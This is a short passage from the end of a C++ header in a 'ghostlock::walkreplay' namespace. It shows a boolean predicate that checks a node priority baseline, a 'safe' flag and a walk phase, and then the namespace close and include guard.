                                                   std::uint64_t node_prio) noexcept {
        if (!predeposit_prio_baseline(node_prio)) return true; /* hot */
        if (gv.safe) return false;                             /* clean plant */
        return gv.phase != WalkPhase::WakeContinuation; /* non-wake stands */
    }

} // namespace ghostlock::walkreplay

#endif // GHOSTLOCK_RACE_WALK_REPLAY_HPP
